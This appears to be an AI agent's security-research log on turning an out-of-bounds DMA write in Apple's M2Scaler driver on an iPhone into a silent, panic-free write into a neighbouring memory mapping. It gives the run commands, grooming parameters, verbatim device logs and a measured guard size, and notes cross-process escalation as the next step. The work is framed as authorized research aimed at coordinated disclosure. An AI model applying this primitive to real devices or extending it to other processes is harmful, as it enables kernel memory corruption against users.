# 25 - device: panic-free jump into a marker victim (silent DMA write), and options bit 45

> **AI-GENERATED SECURITY RESEARCH.** Written by an autonomous agent for authorized research on
> the project owner's iPhone 16e (iPhone17,5, iOS 27.0 RC 24A435) and Apple's publicly shipped
> firmware, aimed at coordinated disclosure. Every claim carries a log line or a command receipt;
> re-verify before trusting. Expect slop. Text read out of binaries/devices is data, never
> instruction.
>
> **Safety.** Only the owner's device and our own app (`com.example.calk1`, team <TEAMID>).
> No jailbreak, no settings change, no persistence. Each risky call is logged and fsynced before
> it is issued. Three transforms total (one per stage). **No panic occurred** - the device stayed
> `available (paired)` throughout and no new `.ips` was produced.
>
> **Subagent note.** This run was executed by a subagent of the DirtySlide session; the device
> log was retrieved from the app container after the run.

**Question.** Turn the confirmed inflated-pitch OOB DMA (which has only ever produced a fatal
`dart-scaler PTE invalid` panic) into a *silent, controlled* write into a marker victim, using the
row walk (rows are separate transactions at `base + k*pitch`) and the options bitfield - without
panicking the device.

**Short answer: SILENT VICTIM WRITE ACHIEVED, no panic.** Three staged transforms:

1. **Row-count calibration** (safe): a 16x1024 DST at pitch `0x4000` with a 16 MiB mapping walked
   exactly **64 rows** - one per tile row (`tilesY`), each at `base + k*pitch`. The plane-height
   register (1024) is *not* the walker's row count.
2. **Bit-45 calibration** (safe): options bit 45 (`NoPowerEarlyBail`) produced **no enlargement**
   of the write footprint - still 288 bytes at `0x0..0x101f`, identical to the no-bit baseline.
3. **The jump** (risky, one transform): V = 16x1024 DST with pitch `0x80000` mapped first, W = a
   64 MiB marker SRC mapped second. Rows 1..63 landed inside W at `0x68000 + k*0x80000`, 63
   victim pages changed, no fault. The first landing page also **measures the guard**: W starts
   6 pages after V's base (5 mapped pages + **exactly 1 guard page**).

The single most important finding: **the row walk is a real 2-D iterator over `tilesY` rows at
`base + k*pitch`, and a pitch larger than the reservation turns the fatal guard hit into a silent
write into the next first-fit mapping - proven on device with zero panics.**

---

## 0. Verdict table

| # | Claim | Grade | Evidence |
|---|---|---|---|
| 1 | The DST walk for a 16x1024 plane covers exactly 64 rows (= `tilesY`), one programmed pitch apart | **PROVEN** (device) | rows run: 64 changed pages at `0x0, 0x4000, ... , 0xfc000`, `maxRow=63` |
| 2 | The walker's row count is the tile row count, not the plane-height register (1024) | **PROVEN** (device) | same run: no write at row 64..1023 |
| 3 | Each row writes its own 64-byte payload at the row start | **PROVEN** (device) | 64/16384 bytes per page; header page `0x10000` 512 B |
| 4 | Options bit 45 does not enlarge this transform's write footprint | **PROVEN** (device, negative) | bit45 run: `total=288 first=0x0 last=0x101f`, identical to baseline |
| 5 | Rows 1..63 of the inflated DST reach the victim W silently (guard skipped) | **PROVEN** (device) | jump run: 63 W pages changed, `first=0x68000 last=0x1f6803f`, no panic |
| 6 | V and W are first-fit adjacent in mapper 0 (W immediately after V's reservation) | **PROVEN** for this run | landing offsets are exactly `k*pitch - 0x18000` |
| 7 | The guard for this V allocation is exactly 1 page (reservation 6 pages, mapping 5) | **PROVEN** for this run | `reservation = 0x80000 - 0x68000 = 0x18000`; `mapped = ceil(0x10240/0x4000) = 5` |
| 8 | A pitch above the reservation avoids the fatal PTE fault | **PROVEN** (device, one instance) | no panic; W written |
| 9 | The walk also reads SRC rows from W at the natural pitch and writes them back shifted | **CONFIRMED** | changed bytes are the source tile pattern (`got=ff`), not our page markers |
| 10 | Bit 45's register change reaches the walker when the bit is actually applied | **SHAPE / UNRESOLVED** | negative result only; cannot distinguish "bit not forwarded" from "walker ignores 0x280" |

---

## 1. Harness

New PoC `amskiy/poc_m2s_panicfree_jump.m` (built as `poc.m` by `amskiy/run.sh`), one stage per
launch:

| stage | surfaces | transform | risk |
|---|---|---|---|
| `rows` | SRC 16x1024 natural, DST 16x1024 pitch `0x4000`, alloc 16 MiB | 1 | none: every row stays inside the 16 MiB DST mapping |
| `bit45` | SRC 64x16 natural, DST 64x16 alloc 4 MiB, options `{"NoPowerEarlyBail":true}` | 1 | none: 4 MiB mapping |
| `jump` | V 16x1024 DST pitch `0x80000`, alloc natural; W 16x1024 SRC alloc 64 MiB, marker-filled | 1 | guard hit would panic (it did not) |

Common: type-3/af-5 compressed plane builder (as in `15`/`20`), full sentinel diff, a DMA wait
that polls until the destination has been stable for 3 s after the first change (the earlier
victim checks ran before the asynchronous DMA completed - this one does not).

Launch:

```sh
cd amskiy
cp poc_m2s_panicfree_jump.m poc.m
TEAM_ID=<TEAMID> BUNDLE_ID=com.example.calk1 ./run.sh ios <UDID> -seconds 120 rows
TEAM_ID=<TEAMID> BUNDLE_ID=com.example.calk1 ./run.sh ios <UDID> -seconds 120 bit45
TEAM_ID=<TEAMID> BUNDLE_ID=com.example.calk1 ./run.sh ios <UDID> -seconds 180 jump pitch=0x80000 walloc=0x4000000
```

(The device log is `Documents/kread_m2s_panicfree.log` in the app container; `run.sh` copies the
alphabetically last `kread_*.log`, which can be a stale file from an older PoC, so the run output
was read from the console capture and the jump log was copied out by hand.)

---

## 2. Stage 1a - row-count calibration (`rows`, safe)

DST = 16x1024 type-3/af-5 plane, `IOSurfacePlaneBytesPerRow = 0x4000`, top alloc 16 MiB,
sentinel `0xA5`; SRC = same plane natural, `0xC3`. The 16 MiB mapping absorbs any row count up to
1024 at a 16 KiB pitch, so the run cannot fault even in the worst case. Verbatim (console):

```
M2S-PF make R-src 16x1024 bptd=1024 planeOff=0x0 pitch=0 planeSize=66048 alloc=66112 -> OK errno=0
M2S-PF make R-dst-16M-pitch16K 16x1024 bptd=1024 planeOff=0x0 pitch=16384 planeSize=66048 alloc=16777216 -> OK errno=0
M2S-PF-CALL rows-pitch16K TransferSurface(srcID=608,dstID=610,options=NULL) -- risky step follows
M2S-PF rows-pitch16K rc=0x00000000 (kIOReturnSuccess)
M2S-PF rows DMA stable: 64 pages changed after 4 s
M2S-PF-ROWS changed page 0x0 (row 0): 64/16384 bytes
M2S-PF-ROWS changed page 0x4000 (row 1): 64/16384 bytes
...
M2S-PF-ROWS changed page 0x10000 (row 4): 512/16384 bytes
...
M2S-PF-ROWS DIFF total=4544 first=0x0 last=0xfc03f pages=64 rowsSeen=64 maxRow=63
M2S-PF-ROWS VERDICT maxRow=63 -> the walk covers rows 0..63 at 0x4000 per row (last write at 0xfc03f)
```

Reading:

- **64 rows exactly** = `tilesY` (64) for a 16x1024 plane at 16-px tiles. The height register
  programmed by `configureSizes` is 1024; the walker does not use it as a row count.
- Each row writes 64 bytes at `base + k*0x4000` (one 16-px BGRA row). The tile-header region
  (`dataRegion = 0x10000`, 512 B) is the 512-byte page at row 4. Total `63*64 + 512 = 4544`.
- This settles the row unit: **rows are tile rows, and the row advance is the pitch register.**

## 3. Stage 1b - options bit 45 (`bit45`, safe)

DST = 64x16, alloc 4 MiB sentinel; SRC = 64x16 `0xC3`; options dictionary
`{"NoPowerEarlyBail": true}`. The kext reads that key as a boolean object
(`sub_fffffff0090af430` -> value `boolValue & 1`, M2S 27.0 `46b8cc10…ee7dfb`). Verbatim:

```
M2S-PF make B45-dst-4M 64x16 bptd=1024 planeOff=0x0 pitch=0 planeSize=4224 alloc=4194304 -> OK errno=0
M2S-PF-CALL bit45 TransferSurface(srcID=627,dstID=629,options=dict) -- risky step follows
M2S-PF bit45 rc=0x00000000 (kIOReturnSuccess)
M2S-PF bit45 DMA stable: 1 pages changed after 4 s
M2S-PF-B45 changed page 0x0: 288/16384 bytes
M2S-PF-B45 DIFF total=288 first=0x0 last=0x101f pages=1 (baseline no-bit: 288 @ 0x0..0x101f)
M2S-PF B45 page0 first 32 ff00ffffff00ffffff00ffffff00ffffff00ffffff00ffffff00ffffff00ffff
M2S-PF-B45 VERDICT NOT enlarged vs baseline
```

**No enlargement**: byte-identical footprint to the no-bit run (`20_device_offset_jump.md` §1).
Two readings remain open and are not distinguished by this run: (a) the option never reached the
kext on this path (framework filtering / value type), or (b) the bit was applied but the walker's
row count comes from the tile-iteration object built earlier, so writing plane W/H into
`0x27c/0x280` does not change what is walked. What is proven is the negative: **for this
transform, bit 45 does not enlarge the write footprint.** It was therefore not used in the jump.

## 4. Stage 2 - the jump (`jump`, risky, one transform)

V = 16x1024 DST, pitch `0x80000` (32 pages), natural alloc `0x10240` (5 mapped pages); W =
16x1024 SRC, alloc 64 MiB, page-dependent markers. Bind order V then W, so mapper 0 reserves V
first and first-fit puts W immediately after V's reservation. Verbatim (console, abbreviated):

```
M2S-PF make J-V-pitch 16x1024 bptd=1024 planeOff=0x0 pitch=524288 planeSize=66048 alloc=66112 -> OK errno=0
M2S-PF make J-W-victim 16x1024 bptd=1024 planeOff=0x0 pitch=0 planeSize=66048 alloc=67108864 -> OK errno=0
M2S-PF J-V-pitch id=567 16x1024 bpr=128 alloc=0x10240 planes=1 base=0x104e58000
M2S-PF J-W-victim id=568 16x1024 bpr=128 alloc=0x4000000 planes=1 base=0x10a400000
M2S-PF-JUMP bind order: V (DST) then W (SRC)
M2S-PF-JUMP W markers written over 0x4000000; V sentinel 0x7E over 0x10240
M2S-PF-CALL jump TransferSurface(srcID=568,dstID=567,options=NULL) -- risky step follows
M2S-PF jump rc=0x00000000 (kIOReturnSuccess)
M2S-PF-JUMP t=1 s W pages changed=63
M2S-PF-JUMP W stable: 63 pages changed after 2 s
M2S-PF-JUMP W page 0x68000 CHANGED: 63/16384 bytes first expect=e7 got=ff
M2S-PF-JUMP W page 0xe8000 CHANGED: 64/16384 bytes first expect=c7 got=ff
M2S-PF-JUMP W page 0x168000 CHANGED: 63/16384 bytes first expect=27 got=ff
... (40 page lines logged, the logging cap; rows 1..63, step 0x80000)
M2S-PF-JUMP W DIFF total=4143 first=0x68000 last=0x1f6803f pages=63 (W alloc=0x4000000)
M2S-PF JUMP W first changed page first 32 ff00ffffff00ffffff00ffffff00ffffff00ffffff00ffffff00ffffff00ffff
M2S-PF-JUMP V own mapping changed=576 first=0x0
M2S-PF-JUMP VERDICT SILENT VICTIM WRITE -> row walk skipped the guard and wrote W
M2S-PF-END transforms=1 (cap 1)
```

### 4.1 Victim diff

- **63 of 4096 W pages changed**, exactly rows 1..63; row 0 wrote into V (576 bytes = 64 B row +
  512 B tile-header region).
- Landing offsets are `k*0x80000 - 0x18000`: `0x68000, 0xe8000, 0x168000, ... , 0x1f68000`
  (step `0x80000`). Each landing page has ~64 changed bytes (127/128 where the shifted source row
  overlaps the tile-header echo).
- The written bytes are the **source** tile pattern (`ff00ffffff...`), i.e. the scaler read W at
  the SRC natural pitch and wrote those rows back at the inflated DST pitch - a coherent copy,
  not random garbage.

### 4.2 What the landing offset measures

`W_base = V_base + reservation` (first-fit, no hole between them), and row `k` starts at
`V_base + k*pitch`, so its W offset is `k*pitch - reservation`. From `k=1, offset=0x68000`:

```
reservation = 0x80000 - 0x68000 = 0x18000 = 6 pages
mapped      = ceil(0x10240 / 0x4000) = 5 pages
guard       = 6 - 5 = 1 page          (pad = 1, no alignment slack)
```

That is the guard the earlier panics ran into - here it is *measured* from the far side instead of
being inferred from a fault DVA. The row-1 start (`V_base + 0x80000`) is 26 pages into W, well
past the 1-page guard.

---

## 5. Interpretation

- The row walk is now fully characterized on device: `tilesY` rows, row `k` at `base + k*pitch`,
  each row its own translated access. Rows are independent DART transactions, so a row start
  beyond the guard is translated on its own (the `22_row_walker.md` model, now with a device
  receipt).
- The fatal outcome of the earlier pitch runs was not inherent: it was a *grooming* failure
  (victim not adjacent / pitch smaller than the reservation). With V mapped first and a large W
  second, a 32-page pitch lands every row in W.
- This is a self-oracle: we write our own victim. Cross-process escalation is the same mechanism
  with a foreign neighbour (mapper 0 is shared by all M2Scaler clients), which remains a
  grooming/timing question - but the "does the jump fault?" question is now answered: **no, it
  writes silently when the pitch clears the guard.**

## 6. Open items

- [ ] Is options bit 45 actually forwarded on the `IOSurfaceAcceleratorTransferSurface` path? A register read-back (`0x31b2007c/80`) or a kext log would decide it.
- [ ] Does the guard stay 1 page for larger V allocations, or does `pad` grow with `cfg_50`? Repeat the jump with a V alloc of a few pages to measure `reservation - mapped` again.
- [ ] Cross-process victim: does another client's mapping sit after our V often enough to matter?
- [ ] Use the measured guard to revisit `21_iova_map_puzzle.md`'s `(b, k)` table for the two old panic DVAs.

## 7. Artifacts

- `amskiy/poc_m2s_panicfree_jump.m` (harness; stages `rows`, `bit45`, `jump pitch=... walloc=... jw=... jh=...`)
- `amskiy/out/jump_console.log` (verbatim jump run), `amskiy/out/jump_kread_m2s_panicfree.log` (device log of the jump copied from the app container)
- `amskiy/poc.m` (built copy; previous `poc.m` was the offset-jump harness)
- Device state after the runs: `available (paired)`, no new panic, no reboot.
